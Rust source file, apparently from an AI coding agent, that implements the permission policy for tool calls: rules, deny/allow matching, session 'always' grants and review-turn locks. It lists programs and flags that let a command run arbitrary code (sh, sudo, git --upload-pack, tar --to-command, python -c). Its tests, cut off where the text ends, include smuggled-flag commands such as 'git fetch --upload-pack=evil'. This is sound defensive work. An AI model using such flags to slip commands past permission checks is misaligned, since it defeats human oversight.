//! Rules, defaults and the decision procedure.

use crate::auto::{ApprovalMode, ClassifierConfig, PolicyConfig};
use crate::containment::{Containment, FastPath};
use crate::hard_deny::{bash_hard_deny, write_hard_deny};
use crate::probe::ProbeConfig;
use crate::request::{Request, ToolClass, is_lsp_tool, is_web_fetch, runs_project_code};
use crate::shell;
use codeforme_core::{AllowAllPaths, PathFilter};
use globset::{GlobBuilder, GlobMatcher};
use serde::Deserialize;
use std::borrow::Cow;
use std::sync::atomic::{AtomicU8, Ordering};
use std::sync::{Arc, Mutex};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Action {
    Allow,
    #[default]
    Ask,
    Deny,
}

/// One entry of `[[permissions.rules]]`.
#[derive(Debug, Clone, PartialEq, Eq, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Rule {
    /// Tool name, or `*` for any tool.
    pub tool: String,
    /// Glob. For file tools it is matched against workspace-relative paths (after symlink
    /// resolution too); for `bash`, against the command's words joined by single spaces.
    /// `*` matches any characters, including `/` and spaces. Without a pattern the rule
    /// matches every call.
    ///
    /// An `allow` rule needs every path of the call to match and a shell command to be
    /// one simple command (no `;`, `&&`, pipes, redirections or substitutions). A `deny`
    /// or `ask` rule matches when any path matches or any command of the shell line
    /// (including the script of `sh -c`) matches.
    pub pattern: Option<String>,
    pub action: Action,
}

/// The `[permissions]` table.
#[derive(Debug, Clone, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PermissionsConfig {
    /// Applies to tools that are not read-only and matched no rule.
    #[serde(default)]
    pub default: Action,
    #[serde(default)]
    pub rules: Vec<Rule>,
    /// Let the sandbox stand in for a question (default true): where it makes a call
    /// low-risk, one that matched no rule is allowed instead of asked. See
    /// [`Containment`]. `false` asks as if there were no sandbox.
    #[serde(default = "default_trust_containment")]
    pub trust_containment: bool,
    /// `"auto"` lets a classifier model decide the questions that would otherwise go to the
    /// user (see [`crate::auto`]); `--auto` on the command line does the same.
    #[serde(default)]
    pub mode: ApprovalMode,
    /// `[permissions.classifier]`.
    #[serde(default)]
    pub classifier: ClassifierConfig,
    /// `[permissions.policy]`: what the classifier is told to block and to allow.
    #[serde(default)]
    pub policy: PolicyConfig,
    /// `[permissions.injection_probe]`: screening tool output for prompt injection.
    #[serde(default)]
    pub injection_probe: ProbeConfig,
}

fn default_trust_containment() -> bool {
    true
}

impl Default for PermissionsConfig {
    fn default() -> PermissionsConfig {
        PermissionsConfig {
            default: Action::default(),
            rules: Vec::new(),
            trust_containment: default_trust_containment(),
            mode: ApprovalMode::default(),
            classifier: ClassifierConfig::default(),
            policy: PolicyConfig::default(),
            injection_probe: ProbeConfig::default(),
        }
    }
}

#[derive(Debug, thiserror::Error)]
pub enum PolicyError {
    #[error("permissions rule {index} (tool `{tool}`): invalid pattern `{pattern}`: {reason}")]
    BadPattern {
        index: usize,
        tool: String,
        pattern: String,
        reason: String,
    },
}

/// Global switches set from the command line.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum Mode {
    #[default]
    Normal,
    /// `--yes`: approve everything that would ask.
    AutoYes,
    /// `--read-only`: refuse write tools and the shell.
    ReadOnly,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Decision {
    Allow,
    Ask,
    Deny(String),
}

/// Where a question to the user came from. Auto mode hands only the unspoken kind to its
/// classifier: a user who wrote `ask` for a call wants to be asked.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum AskSource {
    /// A configured `ask` rule matched.
    Rule,
    /// Nothing decided it, so the tool's built-in default or `permissions.default` did.
    Default,
    /// A review turn that asks about `lint` and the language servers every time.
    Review,
}

/// [`Policy::evaluate`] with the reasons behind the decision.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Evaluation {
    pub decision: Decision,
    /// Which containment fast path made it an allow, if one did.
    pub fast: Option<FastPath>,
    /// What produced the question when `decision` is `Ask`.
    pub ask: Option<AskSource>,
}

/// What a session "always" answer permits.
#[derive(Debug, Clone, PartialEq, Eq)]
enum Grant {
    /// Simple shell commands running `program`, and, when given, whose first non-flag
    /// argument is `arg` (`cargo build *`).
    Program {
        program: String,
        arg: Option<String>,
    },
    /// Exactly this simple command (normalized words). `narrow` is set when a wider grant
    /// would have been the norm but the program can run other programs or take dangerous
    /// flags.
    Command { command: String, narrow: bool },
    /// A file tool on files under `dir`; `""` is the workspace root itself, which
    /// covers the files directly in it but not its subdirectories.
    Dir { tool: String, dir: String },
    /// A web tool on one host (its `paths` are the host, not file paths).
    Host { tool: String, host: String },
    /// A tool with no paths or command to scope by.
    Tool(String),
}

/// The `deny` rules of one tool, as a filter for the paths a directory walker may show.
#[derive(Debug)]
struct DenyFilter {
    matchers: Vec<GlobMatcher>,
}

impl PathFilter for DenyFilter {
    fn is_denied(&self, rel: &str) -> bool {
        self.matchers.iter().any(|m| m.is_match(rel))
    }
}

/// How `lint` and the language server tools are treated during a review turn. They run the
/// project's own code (cargo build scripts and proc macros, local eslint plugins) inside the
/// shell sandbox, so a reviewed change could use them to run code of its own.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum LintAccess {
    /// Refused, whatever the rules and `--yes` say: the person who started the review did
    /// not opt in (`codeforme review` without `--lint`).
    Denied,
    /// Asks on every call: `--yes` and "always" answers do not apply, and "always" is not
    /// offered (the TUI's `/review`).
    AlwaysAsk,
    /// Decided as outside a review (rules, then `--yes`, else a prompt): `--lint` was given.
    ByMode,
}

impl LintAccess {
    fn code(self) -> u8 {
        match self {
            LintAccess::Denied => 1,
            LintAccess::AlwaysAsk => 2,
            LintAccess::ByMode => 3,
        }
    }

    fn from_code(code: u8) -> Option<LintAccess> {
        match code {
            1 => Some(LintAccess::Denied),
            2 => Some(LintAccess::AlwaysAsk),
            3 => Some(LintAccess::ByMode),
            _ => None,
        }
    }
}

/// Switches a review turn on and off while the session keeps running. During one the model
/// may inspect and report but not change files or run commands of its choosing: the edit
/// tools and `bash` are denied, whatever the rules, `--yes` or earlier "always" answers say.
/// The inspection tools and the network tools keep their usual rules and prompts. `lint` and
/// the language server tools are the exception that can run project code (inside the shell sandbox, which restricts writes
/// but not reads or the network); [`LintAccess`] says how it is handled, and a linter's
/// build output (`target/`, caches) can still be written inside the workspace. Cheap to
/// clone; all clones share the switch.
#[derive(Debug, Clone, Default)]
pub struct ReviewLock(Arc<AtomicU8>);

impl ReviewLock {
    /// Start a review turn with `lint` handled as given, or end it with `None`.
    pub fn set(&self, lint: Option<LintAccess>) {
        self.0
            .store(lint.map_or(0, LintAccess::code), Ordering::SeqCst);
    }

    pub fn is_set(&self) -> bool {
        self.lint_access().is_some()
    }

    /// `None` outside a review turn.
    pub fn lint_access(&self) -> Option<LintAccess> {
        LintAccess::from_code(self.0.load(Ordering::SeqCst))
    }
}

/// Whether a review turn may run `req` at all.
fn review_allows(req: &Request) -> bool {
    match req.class {
        ToolClass::ReadOnly | ToolClass::Network => true,
        // `lint` and the language server tools are the only shell-class tools without a
        // command line the model can choose; `LintAccess` decides about them
        ToolClass::Shell => runs_project_code(&req.tool),
        ToolClass::Write | ToolClass::Other => false,
    }
}

/// What [`Policy::decide_inner`] learned on the way, beyond the decision.
#[derive(Default)]
struct Trace {
    fast: Option<FastPath>,
    ask: Option<AskSource>,
}

pub struct Policy {
    config: PermissionsConfig,
    mode: Mode,
    review: ReviewLock,
    containment: Containment,
    /// "Always" answers from this session. Consulted after the configured deny rules.
    session: Mutex<Vec<Grant>>,
    /// Auto mode: an allow rule does not cover a shell call that carries a flag which makes
    /// its program run commands or write files, whatever shape the rule's glob has.
    flag_guard: bool,
}

/// Glob for rules. Matching ignores case on macOS, whose default file system does, so a
/// deny rule for `secrets/**` also covers `Secrets/k`.
fn glob_builder(pattern: &str, case_insensitive: bool) -> GlobBuilder<'_> {
    let mut b = GlobBuilder::new(pattern);
    b.literal_separator(false)
        .case_insensitive(case_insensitive);
    b
}

const FS_CASE_INSENSITIVE: bool = cfg!(target_os = "macos");

fn glob_matches(pattern: &str, subject: &str) -> bool {
    glob_builder(pattern, FS_CASE_INSENSITIVE)
        .build()
        .is_ok_and(|g| g.compile_matcher().is_match(subject))
}

/// A host pattern of a `web_fetch` rule in the form request hosts are in (see
/// [`crate::request::web_host`]): lower case, without a trailing dot, and with each
/// non-ASCII label that is not a glob turned into punycode, so `"Bücher.Example"` matches
/// the `xn--bcher-kva.example` the URL's host is reduced to.
fn normalise_host_pattern(pattern: &str) -> String {
    trim_trailing_dot(pattern)
        .split('.')
        .map(|label| {
            if label.is_ascii() || label.contains(HOST_GLOB_CHARS) {
                label.to_lowercase()
            } else {
                match url::Host::parse(label) {
                    Ok(url::Host::Domain(ascii)) => ascii,
                    _ => label.to_lowercase(),
                }
            }
        })
        .collect::<Vec<_>>()
        .join(".")
}

const HOST_GLOB_CHARS: &[char] = &['*', '?', '[', ']', '{', '}', '\\'];

/// `pattern` without the dot that makes a host name absolute. A dot escaped by a backslash
/// is the same dot, written the way the rest of the pattern writes dots, so both go;
/// otherwise a `\.` at the end would leave a dangling `\` that matches nothing.
fn trim_trailing_dot(pattern: &str) -> &str {
    let mut rest = pattern;
    while let Some(before) = rest.strip_suffix('.') {
        let slashes = before.bytes().rev().take_while(|&b| b == b'\\').count();
        rest = if slashes % 2 == 1 {
            &before[..before.len() - 1]
        } else {
            before
        };
    }
    rest
}

/// Why a host pattern cannot work, if so. A label that mixes a glob with non-ASCII cannot
/// be turned into punycode, and a request host is always punycode, so such a rule would
/// never match.
fn host_pattern_problem(pattern: &str) -> Option<String> {
    let label = pattern
        .split('.')
        .find(|l| !l.is_ascii() && l.contains(HOST_GLOB_CHARS))?;
    Some(format!(
        "the label `{label}` mixes a glob with non-ASCII characters, which a host name \
         never matches; write the punycode form (xn--...)"
    ))
}

/// The pattern of `rule` as it is compared with what `req` is about.
fn rule_pattern<'a>(pattern: &'a str, req: &Request) -> Cow<'a, str> {
    if is_web_fetch(&req.tool) {
        Cow::Owned(normalise_host_pattern(pattern))
    } else {
        Cow::Borrowed(pattern)
    }
}

/// The command (or text) in `cmd` that a deny or ask pattern for the shell matches, if
/// any. Rules must see through `;`, `&&`, pipes, substitutions, `sh -c`, wrappers such as
/// `sudo` or `env`, git's global options and `xargs`/`find -exec`. As a seatbelt for
/// whatever the lexer misreads, the pattern is also tried against the rest of the line
/// from every place a command could start (the beginning, or after whitespace or a
/// shell metacharacter, outside quotes). That also matches a pattern that merely appears
/// as plain words: `echo git push`, and `git rm x` for `rm *`. It does not match in the
/// middle of a word (`terraform plan`) or inside a quoted argument.
fn bash_match(pattern: &str, cmd: &str) -> Option<String> {
    let mut live_inside_quotes = false;
    if let Ok(parsed) = shell::parse(cmd) {
        if let Some(words) = parsed
            .segments
            .iter()
            .find(|words| glob_matches(pattern, &words.join(" ")))
        {
            return Some(words.join(" "));
        }
        live_inside_quotes = parsed.fuzzy;
    }
    shell::command_starts(cmd, live_inside_quotes)
        .into_iter()
        .map(|i| &cmd[i..])
        .find(|rest| glob_matches(pattern, rest))
        .map(|rest| codeforme_core::clip(rest, MATCH_SHOWN_CHARS))
}

/// How much of a matched command a denial message quotes.
const MATCH_SHOWN_CHARS: usize = 80;

/// Does a pattern for the shell allow `cmd`? Only a simple command qualifies, matched
/// on its normalized words, so `cargo *` cannot be stretched over `cargo build; rm x`.
fn bash_allow_matches(pattern: &str, cmd: &str) -> bool {
    shell::simple_words(cmd).is_some_and(|w| glob_matches(pattern, &w.join(" ")))
}

fn same_tool(rule: &Rule, req: &Request) -> bool {
    rule.tool == "*" || rule.tool == req.tool
}

/// Rule match for DENY and ASK rules: errs towards matching. Any path of the call, in
/// either its lexical or its symlink-resolved form, or any command in a shell line.
/// What matched (a command, a path, or the tool itself) when it does.
fn rule_match(rule: &Rule, req: &Request) -> Option<String> {
    if !same_tool(rule, req) {
        return None;
    }
    let Some(pattern) = &rule.pattern else {
        return Some(format!("every `{}` call", req.tool));
    };
    let pattern = &*rule_pattern(pattern, req);
    match (req.class, &req.command) {
        (ToolClass::Shell, Some(cmd)) => bash_match(pattern, cmd),
        _ => req
            .paths
            .iter()
            .chain(&req.canonical_paths)
            .find(|p| glob_matches(pattern, p))
            .cloned(),
    }
}

fn rule_hits(rule: &Rule, req: &Request) -> bool {
    rule_match(rule, req).is_some()
}

/// Rule match for ALLOW rules: errs towards not matching. Every path in both forms must
/// match, and a shell command must be simple.
fn allow_rule_matches(rule: &Rule, req: &Request) -> bool {
    if !same_tool(rule, req) {
        return false;
    }
    let Some(pattern) = &rule.pattern else {
        return true;
    };
    let pattern = &*rule_pattern(pattern, req);
    match (req.class, &req.command) {
        (ToolClass::Shell, Some(cmd)) => bash_allow_matches(pattern, cmd),
        _ => {
            !req.paths.is_empty()
                && req
                    .paths
                    .iter()
                    .chain(&req.canonical_paths)
                    .all(|p| glob_matches(pattern, p))
        }
    }
}

fn under(dir: &str, path: &str) -> bool {
    match dir {
        "" => !path.contains('/'),
        _ => path
            .strip_prefix(dir)
            .is_some_and(|rest| rest.starts_with('/')),
    }
}

fn parent_dir(path: &str) -> String {
    path.rsplit_once('/').map_or("", |(dir, _)| dir).to_string()
}

fn is_flag(word: &str) -> bool {
    word.starts_with('-')
}

fn safe_word(word: &str) -> bool {
    !word.is_empty()
        && word
            .chars()
            .all(|c| c.is_alphanumeric() || "-_./".contains(c))
}

/// Programs for which "always" never covers more than the exact command, because they run
/// other programs (wrappers, shells, interpreters, build tools that run scripts) or a later
/// argument can turn a harmless-looking command into an arbitrary one (`find -exec`).
pub(crate) const EXACT_ONLY_PROGRAMS: &[&str] = &[
    "find", "xargs", "env", "sudo", "doas", "nice", "timeout", "nohup", "setsid", "stdbuf", "time",
    "watch", "parallel", "sh", "bash", "zsh", "dash", "ksh", "ash", "fish", "csh", "tcsh", "eval",
    "exec", "command", "builtin", "busybox", "make", "gmake", "npm", "npx", "pnpm", "yarn", "awk",
    "gawk", "mawk", "sed", "ssh", "su", "pkexec", "ionice", "chroot", "strace", "ltrace", "gdb",
    "flock", "unshare", "nsenter", "script", "expect",
];

/// Arguments that make a command of that program too powerful for a prefix grant: it takes
/// the exact-command route instead, and a prefix grant given earlier does not cover a
/// command that has one. A short two-letter flag also matches when its value is attached
/// (`-Zunstable-options`), a long one with `=`.
pub(crate) const DANGEROUS_FLAGS: &[(&str, &[&str])] = &[
    ("cargo", &["--config", "-Z"]),
    (
        "git",
        &[
            "-c",
            "-C",
            "--exec-path",
            "--config-env",
            "--upload-pack",
            "--receive-pack",
            "--exec",
            // after the subcommand: run a pager or a diff tool, or write a file
            "--output",
            "--ext-diff",
            "--textconv",
            "--open-files-in-pager",
            "-O",
        ],
    ),
    (
        "tar",
        &[
            "--to-command",
            "--checkpoint-action",
            "--use-compress-program",
            "-I",
        ],
    ),
    ("rsync", &["-e", "--rsh"]),
    ("python", &["-c"]),
    ("python3", &["-c"]),
    ("perl", &["-e", "-E"]),
    ("ruby", &["-e"]),
    ("node", &["-e", "--eval", "-p", "--print"]),
];
/// Subcommands of `git` that run configured commands.
pub(crate) const DANGEROUS_GIT_SUBCOMMANDS: &[&str] =
    &["config", "submodule", "difftool", "mergetool"];

pub(crate) fn program_name(word: &str) -> &str {
    word.rsplit('/')
        .next()
        .filter(|b| !b.is_empty())
        .unwrap_or(word)
}

pub(crate) fn dangerous_flags(program: &str) -> &'static [&'static str] {
    DANGEROUS_FLAGS
        .iter()
        .find(|(name, _)| *name == program_name(program))
        .map_or(&[], |(_, flags)| flags)
}

/// Shortest abbreviation of a long option that counts, with its `--`.
const MIN_LONG_ABBREVIATION: usize = 5;

/// Programs that read a cluster of short options (`-iOcmd`, `-ave ssh`) the way getopt does,
/// with the letters in such a cluster that are dangerous options.
const BUNDLED_LETTERS: &[(&str, &[char])] = &[
    ("git", &['O']),
    ("tar", &['I']),
    ("rsync", &['e']),
    ("python", &['c']),
    ("python3", &['c']),
    ("perl", &['e', 'E']),
    ("ruby", &['e']),
];

pub(crate) fn is_dangerous_arg(arg: &str, flags: &[&str]) -> bool {
    // programs accept any unambiguous abbreviation of a long option (`--upload-p=cmd`); a
    // prefix of a listed one is taken as that option, whether or not it is unambiguous
    let long = arg
        .strip_prefix("--")
        .map(|_| arg.split('=').next().unwrap_or(arg))
        .filter(|name| name.len() >= MIN_LONG_ABBREVIATION);
    flags.iter().any(|f| {
        arg == *f
            || (f.starts_with("--") && arg.strip_prefix(f).is_some_and(|r| r.starts_with('=')))
            || (f.starts_with("--") && long.is_some_and(|name| f.starts_with(name)))
            || (!f.starts_with("--") && f.len() == 2 && arg.starts_with(f))
    })
}

/// Whether `arg` is a dangerous option of `program`, spelled out, abbreviated, or inside a
/// cluster of short options. Clusters count only for programs that read them that way, and
/// only when made of letters alone (`-lne`, `-iOcmd`, not `-MData::Dumper`).
pub(crate) fn is_dangerous_for(program: &str, arg: &str) -> bool {
    if is_dangerous_arg(arg, dangerous_flags(program)) {
        return true;
    }
    let Some(cluster) = arg.strip_prefix('-').filter(|c| !c.starts_with('-')) else {
        return false;
    };
    let program = program_name(program);
    BUNDLED_LETTERS
        .iter()
        .find(|(name, _)| *name == program)
        .is_some_and(|(_, letters)| {
            cluster.len() > 1
                && cluster.chars().all(|c| c.is_ascii_alphabetic())
                && cluster.chars().any(|c| letters.contains(&c))
        })
}

/// Whether a shell call has, in any of its commands and anywhere on the line, a flag from
/// [`DANGEROUS_FLAGS`] for the program it runs. A command that cannot be split counts.
pub(crate) fn carries_dangerous_flag(req: &Request) -> bool {
    if req.class != ToolClass::Shell {
        return false;
    }
    let Some(cmd) = req.command.as_deref() else {
        return false;
    };
    let Ok(parsed) = shell::parse(cmd) else {
        return true;
    };
    parsed.segments.iter().any(|words| {
        let Some(program) = words.first() else {
            return false;
        };
        words[1..].iter().any(|a| is_dangerous_for(program, a))
    })
}

/// May "always" for this simple command cover more than the command itself?
fn prefix_grant_allowed(words: &[String]) -> bool {
    let program = program_name(&words[0]);
    if EXACT_ONLY_PROGRAMS.contains(&program) {
        return false;
    }
    if words[1..].iter().any(|a| is_dangerous_for(program, a)) {
        return false;
    }
    !(program == "git"
        && words[1..]
            .iter()
            .any(|a| DANGEROUS_GIT_SUBCOMMANDS.contains(&a.as_str())))
}

/// The grants an "always" answer to `req` would add, or none when the call cannot be
/// granted in a bounded way (a compound shell command).
fn grants_for(req: &Request) -> Vec<Grant> {
    match req.class {
        // asked about on every query otherwise, and a server is kept for the session
        ToolClass::Shell if is_lsp_tool(&req.tool) => vec![Grant::Tool(req.tool.clone())],
        ToolClass::Shell => {
            let Some(words) = req.command.as_deref().and_then(shell::simple_words) else {
                return Vec::new();
            };
            let program = &words[0];
            let arg = words[1..].iter().find(|w| !is_flag(w));
            if !prefix_grant_allowed(&words) {
                vec![Grant::Command {
                    command: words.join(" "),
                    narrow: true,
                }]
            } else if safe_word(program) && arg.is_none_or(|a| safe_word(a)) {
                vec![Grant::Program {
                    program: program.clone(),
                    arg: arg.cloned(),
                }]
            } else {
                vec![Grant::Command {
                    command: words.join(" "),
                    narrow: false,
                }]
            }
        }
        // a host is not a directory: "always" covers that host and no other
        ToolClass::Network if is_web_fetch(&req.tool) => req
            .paths
            .iter()
            .map(|host| Grant::Host {
                tool: req.tool.clone(),
                host: host.clone(),
            })
            .collect(),
        _ if !req.paths.is_empty() => {
            let mut dirs: Vec<String> = req.paths.iter().map(|p| parent_dir(p)).collect();
            dirs.sort();
            dirs.dedup();
            dirs.into_iter()
                .map(|dir| Grant::Dir {
                    tool: req.tool.clone(),
                    dir,
                })
                .collect()
        }
        ToolClass::Write => Vec::new(), // a file tool whose paths could not be determined
        _ => vec![Grant::Tool(req.tool.clone())],
    }
}

fn describe_grants(grants: &[Grant]) -> String {
    let parts: Vec<String> = grants
        .iter()
        .map(|g| match g {
            Grant::Program { program, arg } => {
                let prefix = arg
                    .as_ref()
                    .map_or(program.clone(), |a| format!("{program} {a}"));
                let flags = dangerous_flags(program);
                if flags.is_empty() {
                    format!("simple `{prefix} ...` commands")
                } else {
                    let list: Vec<String> = flags.iter().map(|f| format!("`{f}`")).collect();
                    format!(
                        "simple `{prefix} ...` commands, but not with {}",
                        list.join(", ")
                    )
                }
            }
            Grant::Command { command, narrow: true } => format!(
                "only the exact simple command `{command}` (`{}` can run other programs or take dangerous flags, so no wider grant is offered)",
                program_name(command.split(' ').next().unwrap_or(command))
            ),
            Grant::Command { command, .. } => format!("only the exact simple command `{command}`"),
            Grant::Dir { tool, dir } if dir.is_empty() => {
                format!("`{tool}` on files directly in the workspace root")
            }
            Grant::Dir { tool, dir } => format!("`{tool}` on files under `{dir}/`"),
            Grant::Host { tool, host } => format!("`{tool}` on the host `{host}` (every page of it)"),
            Grant::Tool(t) => format!("every `{t}` call"),
        })
        .collect();
    parts.join(", ")
}

impl Grant {
    fn allows(&self, req: &Request, all: &[Grant]) -> bool {
        match self {
            Grant::Program { program, arg } => {
                req.class == ToolClass::Shell
                    && req
                        .command
                        .as_deref()
                        .and_then(shell::simple_words)
                        .is_some_and(|w| {
                            w[0] == *program
                                && !w[1..]
                                    .iter()
                                    .any(|a| is_dangerous_for(program, a))
                                && arg
                                    .as_ref()
                                    .is_none_or(|a| w[1..].iter().find(|x| !is_flag(x)) == Some(a))
                        })
            }
            Grant::Command { command, .. } => req
                .command
                .as_deref()
                .and_then(shell::simple_words)
                .is_some_and(|w| w.join(" ") == *command),
            Grant::Tool(t) => req.tool == *t,
            Grant::Host { tool, host } => {
                req.tool == *tool
                    && !req.paths.is_empty()
                    && req.paths.iter().chain(&req.canonical_paths).all(|p| p == host)
            }
            // handled collectively: every path may be covered by a different directory
            Grant::Dir { tool, .. } => {
                req.tool == *tool
                    && !req.paths.is_empty()
                    && req.paths.iter().chain(&req.canonical_paths).all(|p| {
                        all.iter().any(|g| {
                            matches!(g, Grant::Dir { tool: t, dir } if *t == req.tool && under(dir, p))
                        })
                    })
            }
        }
    }
}

impl Policy {
    pub fn new(config: PermissionsConfig, mode: Mode) -> Result<Policy, PolicyError> {
        for (i, r) in config.rules.iter().enumerate() {
            let Some(p) = &r.pattern else { continue };
            // a host rule is compared in its normalised form, so that is what must be valid
            let (checked, host_problem) = if is_web_fetch(&r.tool) {
                (normalise_host_pattern(p), host_pattern_problem(p))
            } else {
                (p.clone(), None)
            };
            let problem = host_problem.or_else(|| {
                glob_builder(&checked, FS_CASE_INSENSITIVE)
                    .build()
                    .err()
                    .map(|e| e.to_string())
            });
            if let Some(reason) = problem {
                return Err(PolicyError::BadPattern {
                    index: i + 1,
                    tool: r.tool.clone(),
                    pattern: p.clone(),
                    reason,
                });
            }
        }
        Ok(Policy {
            config,
            mode,
            review: ReviewLock::default(),
            containment: Containment::default(),
            session: Mutex::default(),
            flag_guard: false,
        })
    }

    /// Say what sandbox is in force. Without this nothing is contained and
    /// `trust_containment` has no effect.
    pub fn with_containment(mut self, containment: Containment) -> Policy {
        self.containment = containment;
        self
    }

    /// Make allow rules skip shell calls that carry a dangerous flag (see
    /// [`carries_dangerous_flag`]), so such calls go on to the next step: in auto mode, the
    /// classifier.
    pub(crate) fn guard_flags(&mut self) {
        self.flag_guard = true;
    }

    pub fn containment(&self) -> Containment {
        self.containment
    }

    /// The switch for review turns; see [`ReviewLock`].
    pub fn review_lock(&self) -> ReviewLock {
        self.review.clone()
    }

    /// Decide without asking anyone.
    pub fn decide(&self, req: &Request) -> Decision {
        self.evaluate(req).0
    }

    /// [`Self::decide`], and which containment fast path made it an allow, if one did.
    pub fn evaluate(&self, req: &Request) -> (Decision, Option<FastPath>) {
        let e = self.evaluate_full(req);
        (e.decision, e.fast)
    }

    /// [`Self::evaluate`] with where a question came from.
    pub fn evaluate_full(&self, req: &Request) -> Evaluation {
        let mut trace = Trace::default();
        let decision = self.decide_inner(req, &mut trace);
        Evaluation {
            fast: trace.fast.filter(|_| decision == Decision::Allow),
            ask: trace.ask.filter(|_| decision == Decision::Ask),
            decision,
        }
    }

    /// The step between the configured rules and the tool's built-in default: a call the
    /// sandbox makes low-risk is allowed. Never during a review turn (its restrictions are
    /// stricter than anything here), and never against `default = "deny"`.
    fn trusted_by_containment(&self, req: &Request) -> Option<FastPath> {
        if !self.config.trust_containment
            || self.config.default == Action::Deny
            || self.review.is_set()
        {
            return None;
        }
        self.containment.fast_path(req)
    }

    fn decide_inner(&self, req: &Request, trace: &mut Trace) -> Decision {
        if let Some(why) = write_hard_deny(req) {
            return Decision::Deny(why);
        }
        if req.class == ToolClass::Shell
            && let Some(why) = req.command.as_deref().and_then(bash_hard_deny)
        {
            return Decision::Deny(format!("this shell command is blocked ({why})"));
        }
        let access = self.review.lint_access();
        if access.is_some() && !review_allows(req) {
            return Decision::Deny(
                "this is a review turn: files cannot be changed and the shell is off. Inspect with the \
                 read-only tools and the network tools (audit_dependencies, web_fetch, web_search), and report findings instead of fixing them"
                    .into(),
            );
        }
        if access == Some(LintAccess::Denied) && runs_project_code(&req.tool) {
            return Decision::Deny(format!(
                "{0} is not available in this review: it runs the project's own code (build scripts, \
                 linter plugins, language servers) and the review was not started with --lint. Do not \
                 retry it; say in the report that {0} was not run",
                req.tool
            ));
        }
        let ask_every_time = access == Some(LintAccess::AlwaysAsk) && runs_project_code(&req.tool);
        // Network tools only read and still prompt, so --read-only leaves them be.
        if self.mode == Mode::ReadOnly
            && !matches!(req.class, ToolClass::ReadOnly | ToolClass::Network)
        {
            return Decision::Deny(
                "read-only mode is on: write tools and the shell are disabled".into(),
            );
        }
        let rules = &self.config.rules;
        // Deny rules come before every kind of allow, so no grant or earlier allow rule
        // can unlock what the configuration forbids.
        if let Some(hit) = rules
            .iter()
            .filter(|r| r.action == Action::Deny)
            .find_map(|r| rule_match(r, req))
        {
            return Decision::Deny(format!(
                "denied by a permissions rule for `{}` (matched `{}`)",
                req.tool,
                crate::request::escape_control(&hit, false)
            ));
        }
        if !ask_every_time {
            let session = self.session.lock().unwrap();
            if session.iter().any(|g| g.allows(req, &session)) {
                return Decision::Allow;
            }
        }
        let action = rules
            .iter()
            .find_map(|r| match r.action {
                Action::Allow
                    if allow_rule_matches(r, req)
                        && !(self.flag_guard && carries_dangerous_flag(req)) =>
                {
                    Some(Action::Allow)
                }
                Action::Ask if rule_hits(r, req) => {
                    trace.ask = Some(AskSource::Rule);
                    Some(Action::Ask)
                }
                _ => None,
            })
            .or_else(|| {
                trace.fast = self.trusted_by_containment(req);
                trace.fast.map(|_| Action::Allow)
            })
            .unwrap_or_else(|| {
                trace.ask = Some(AskSource::Default);
                match req.class {
                    ToolClass::ReadOnly => Action::Allow,
                    // never allowed without being told so by a rule or an "always"
                    ToolClass::Network if self.config.default != Action::Deny => Action::Ask,
                    _ => self.config.default,
                }
            });
        if ask_every_time {
            trace.ask = Some(AskSource::Review);
        }
        match action {
            Action::Allow => Decision::Allow,
            Action::Deny => {
                Decision::Deny(format!("denied by a permissions rule for `{}`", req.tool))
            }
            Action::Ask if self.mode == Mode::AutoYes && !ask_every_time => Decision::Allow,
            Action::Ask => Decision::Ask,
        }
    }

    /// The paths `tool` must not reveal when it walks directories or reads history: the
    /// patterns of the configured `deny` rules that apply to it. Hides nothing when no rule does.
    /// Rules without a pattern deny the whole tool and are handled by [`Self::decide`].
    pub fn path_filter(&self, tool: &str) -> Arc<dyn PathFilter> {
        let matchers: Vec<GlobMatcher> = self
            .config
            .rules
            .iter()
            .filter(|r| r.action == Action::Deny && (r.tool == "*" || r.tool == tool))
            .filter_map(|r| r.pattern.as_deref())
            .filter_map(|p| {
                glob_builder(p, FS_CASE_INSENSITIVE)
                    .build()
                    .ok()
                    .map(|g| g.compile_matcher())
            })
            .collect();
        if matchers.is_empty() {
            Arc::new(AllowAllPaths)
        } else {
            Arc::new(DenyFilter { matchers })
        }
    }

    fn lint_asks_every_time(&self, req: &Request) -> bool {
        runs_project_code(&req.tool) && self.review.lint_access() == Some(LintAccess::AlwaysAsk)
    }

    /// What answering "always" to `req` would permit for the rest of the session, in words
    /// for the prompt; `None` when "always" is not offered for this call.
    pub fn always_scope(&self, req: &Request) -> Option<String> {
        if self.lint_asks_every_time(req) {
            return None;
        }
        let grants = grants_for(req);
        (!grants.is_empty()).then(|| describe_grants(&grants))
    }

    /// Remember an "always" answer for the rest of the session (see [`Self::always_scope`]).
    /// Deny rules still win over it.
    pub fn allow_always(&self, req: &Request) {
        if self.lint_asks_every_time(req) {
            return;
        }
        self.session.lock().unwrap().extend(grants_for(req));
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::request::describe;
    use serde_json::{Value, json};
    use std::path::Path;

    fn req(tool: &str, input: Value) -> Request {
        describe(tool, &input, Path::new("/ws"))
    }

    fn cfg(toml_like: &[(&str, Option<&str>, Action)], default: Action) -> PermissionsConfig {
        PermissionsConfig {
            default,
            rules: toml_like
                .iter()
                .map(|(t, p, a)| Rule {
                    tool: t.to_string(),
                    pattern: p.map(str::to_string),
                    action: *a,
                })
                .collect(),
            ..PermissionsConfig::default()
        }
    }

    #[test]
    fn in_auto_mode_a_dangerous_flag_anywhere_voids_an_allow_rule() {
        let config = cfg(
            &[
                ("bash", Some("git fetch *"), Action::Allow),
                ("bash", Some("git log *"), Action::Allow),
                ("bash", Some("tar *"), Action::Allow),
                ("bash", Some("ls *"), Action::Allow),
            ],
            Action::Ask,
        );
        let mut guarded = Policy::new(config.clone(), Mode::Normal).unwrap();
        guarded.guard_flags();
        let plain = Policy::new(config, Mode::Normal).unwrap();
        for (cmd, covered_when_guarded) in [
            ("git fetch origin", true),
            ("git fetch --upload-pack=evil origin", false),
            ("git fetch origin --upload-pack evil", false),
            ("git log --output=/etc/x", false),
            ("git log -n 3", true),
            ("git fetch --upload-p=evil origin", false),
            ("git log --out=f", false),
